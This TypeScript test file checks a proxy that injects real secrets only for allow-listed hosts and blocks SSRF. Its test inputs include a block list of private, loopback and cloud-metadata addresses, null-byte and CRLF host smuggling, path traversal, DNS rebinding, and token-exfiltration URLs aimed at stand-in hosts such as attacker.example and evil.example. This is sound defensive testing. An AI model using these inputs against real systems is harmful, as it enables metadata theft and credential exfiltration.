// @effect-diagnostics nodeBuiltinImport:off
import * as NodeHttp from "node:http";
import { assert, describe, it } from "@effect/vitest";

import {
  isPrivateOrMetadataHost,
  rewriteAuthorizedHeaders,
  runSentinelProxySelfCheck,
  startSentinelProxy,
  type SentinelBinding,
} from "./SentinelProxy.ts";

function sendProxyRequest(
  proxyHost: string,
  proxyPort: number,
  options: {
    readonly method: string;
    readonly targetUrl: string;
    readonly headers?: Readonly<Record<string, string>>;
  },
): Promise<{ readonly statusCode: number; readonly body: string }> {
  return new Promise((resolve, reject) => {
    const req = NodeHttp.request(
      {
        host: proxyHost,
        port: proxyPort,
        method: options.method,
        path: options.targetUrl,
        headers: options.headers,
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on("data", (chunk: Buffer) => chunks.push(chunk));
        res.on("end", () => {
          resolve({
            statusCode: res.statusCode ?? 0,
            body: Buffer.concat(chunks).toString("utf8"),
          });
        });
      },
    );
    req.on("error", reject);
    req.end();
  });
}

describe("SentinelProxy", () => {
  it("deterministically blocks private, loopback, CGNAT, metadata, and smuggled hosts", () => {
    const blocked = [
      "127.0.0.1",
      "127.255.255.254",
      "0.0.0.0",
      "localhost",
      "api.localhost",
      "localhost.",
      "::1",
      "[::1]",
      "::",
      "10.0.0.1",
      "10.255.255.254",
      "172.16.0.1",
      "172.31.255.254",
      "192.168.0.1",
      "192.168.255.254",
      "169.254.169.254",
      "fe80::1",
      "fe80::1%en0",
      "fd00:ec2::254",
      "100.64.0.1",
      "100.127.255.254",
      "::ffff:127.0.0.1",
      "::ffff:169.254.169.254",
      "::ffff:10.0.0.5",
      "0x7f000001",
      "2130706433",
      "0177.0.0.1",
      "metadata.google.internal",
      "api.github.com\0.evil.com",
      "api.github.com\r\n",
      "",
    ];
    for (const host of blocked) {
      assert.isTrue(
        isPrivateOrMetadataHost(host),
        `expected ${JSON.stringify(host)} to be blocked`,
      );
    }

    const allowed = [
      "api.github.com",
      "api.anthropic.com",
      "1.1.1.1",
      "8.8.8.8",
      "172.32.0.1",
      "100.128.0.1",
      "2606:4700:4700::1111",
    ];
    for (const host of allowed) {
      assert.isFalse(
        isPrivateOrMetadataHost(host),
        `expected ${JSON.stringify(host)} to be allowed`,
      );
    }
  });

  it("injects secrets only on exact host + method + path prefix and blocks exfiltration", () => {
    const bindings: readonly SentinelBinding[] = [
      {
        sentinel: "T3_SENTINEL_GITHUB_1",
        secretValue: "ghp_real_secret_token",
        allowedHosts: ["api.github.com"],
        allowedPathPrefixes: ["/repos", "/v1"],
        allowedMethods: ["GET", "POST"],
      },
    ];

    const ok = rewriteAuthorizedHeaders(
      "https://api.github.com/repos/kvnloo/elements/pulls",
      "get",
      { authorization: "Bearer T3_SENTINEL_GITHUB_1", accept: "application/json" },
      bindings,
    );
    assert.isTrue(ok.ok);
    if (ok.ok) {
      assert.equal(ok.headers["authorization"], "Bearer ghp_real_secret_token");
      assert.deepStrictEqual(ok.injectedSentinels, ["T3_SENTINEL_GITHUB_1"]);
    }

    const wrongHost = rewriteAuthorizedHeaders(
      "https://attacker.example/repos/kvnloo/elements",
      "GET",
      { authorization: "Bearer T3_SENTINEL_GITHUB_1" },
      bindings,
    );
    assert.isFalse(wrongHost.ok);
    if (!wrongHost.ok) {
      assert.equal(wrongHost.reason, "unauthorized_sentinel_exfiltration");
      assert.notInclude(wrongHost.sanitizedHeaders["authorization"] ?? "", "T3_SENTINEL_GITHUB_1");
      assert.notInclude(wrongHost.sanitizedHeaders["authorization"] ?? "", "ghp_real_secret_token");
    }

    const wrongMethod = rewriteAuthorizedHeaders(
      "https://api.github.com/repos/kvnloo/elements",
      "DELETE",
      { authorization: "Bearer T3_SENTINEL_GITHUB_1" },
      bindings,
    );
    assert.isFalse(wrongMethod.ok);

    // Path prefix boundary (/v10 must not match /v1) & traversal (/repos/../admin -> /admin)
    for (const badUrl of [
      "https://api.github.com/v10/users",
      "https://api.github.com/repos/../admin",
      "https://attacker.example/leak?token=T3_SENTINEL_GITHUB_1",
    ]) {
      const rejected = rewriteAuthorizedHeaders(
        badUrl,
        "GET",
        { authorization: "Bearer T3_SENTINEL_GITHUB_1" },
        bindings,
      );
      assert.isFalse(rejected.ok, `expected ${badUrl} to be rejected`);
    }
  });

  it("passes its fast deterministic self-check", () => {
    const check = runSentinelProxySelfCheck();
    assert.isTrue(check.ok, check.detail);
  });

  it("proxies authorized requests with real secrets and blocks unauthorized + IMDS requests end-to-end", async () => {
    const received: Array<{ readonly url: string; readonly auth: string | undefined }> = [];
    const upstream = NodeHttp.createServer((req, res) => {
      received.push({
        url: req.url ?? "",
        auth: typeof req.headers.authorization === "string" ? req.headers.authorization : undefined,
      });
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({ ok: true, receivedAuth: req.headers.authorization ?? null }));
    });

    await new Promise<void>((resolve) => upstream.listen(0, "127.0.0.1", () => resolve()));
    const upstreamAddress = upstream.address();
    assert(upstreamAddress !== null && typeof upstreamAddress !== "string");
    const upstreamOrigin = `http://127.0.0.1:${upstreamAddress.port}`;

    const proxy = await startSentinelProxy({
      bindings: [
        {
          sentinel: "T3_SENTINEL_E2E",
          secretValue: "ghp_live_injected_secret",
          allowedHosts: ["api.github.com"],
          allowedPathPrefixes: ["/repos"],
          allowedMethods: ["GET"],
        },
      ],
      testUpstreamMap: {
        "api.github.com": upstreamOrigin,
        "evil.example": upstreamOrigin,
      },
      resolveHostAddresses: async (hostname) =>
        hostname === "rebind.example" ? ["169.254.169.254"] : ["93.184.216.34"],
    });

    try {
      // 1. Authorized host receives real secret header.
      const authorized = await sendProxyRequest(proxy.host, proxy.port, {
        method: "GET",
        targetUrl: "http://api.github.com/repos/kvnloo/elements",
        headers: {
          host: "api.github.com",
          authorization: "Bearer T3_SENTINEL_E2E",
        },
      });
      assert.equal(authorized.statusCode, 200);
      assert.equal(received.length, 1);
      assert.equal(received[0]?.auth, "Bearer ghp_live_injected_secret");

      // 2. Unauthorized host gets 403 and NEVER reaches upstream or sees the secret.
      const unauthorized = await sendProxyRequest(proxy.host, proxy.port, {
        method: "GET",
        targetUrl: "http://evil.example/repos/kvnloo/elements",
        headers: {
          host: "evil.example",
          authorization: "Bearer T3_SENTINEL_E2E",
        },
      });
      assert.equal(unauthorized.statusCode, 403);
      assert.include(unauthorized.body, "unauthorized_sentinel_exfiltration");
      assert.notInclude(unauthorized.body, "ghp_live_injected_secret");
      assert.equal(received.length, 1);

      // 3. Cloud IMDS 169.254.169.254 gets 403 SSRF block.
      const imds = await sendProxyRequest(proxy.host, proxy.port, {
        method: "GET",
        targetUrl: "http://169.254.169.254/latest/meta-data/",
        headers: { host: "169.254.169.254" },
      });
      assert.equal(imds.statusCode, 403);
      assert.include(imds.body, "ssrf_blocked");

      // 4. Loopback target gets 403 SSRF block.
      const loopback = await sendProxyRequest(proxy.host, proxy.port, {
        method: "GET",
        targetUrl: `http://127.0.0.1:${upstreamAddress.port}/repos/kvnloo/elements`,
        headers: { host: `127.0.0.1:${upstreamAddress.port}` },
      });
      assert.equal(loopback.statusCode, 403);
      assert.include(loopback.body, "ssrf_blocked");
      assert.equal(received.length, 1);

      // 5. DNS rebinding to metadata IP gets 403 ssrf_dns_blocked.
      const rebind = await sendProxyRequest(proxy.host, proxy.port, {
        method: "GET",
        targetUrl: "http://rebind.example/latest/meta-data/",
        headers: { host: "rebind.example" },
      });
      assert.equal(rebind.statusCode, 403);
      assert.include(rebind.body, "ssrf_dns_blocked");
    } finally {
      await proxy.close();
      await new Promise<void>((resolve) => upstream.close(() => resolve()));
    }
  });
});
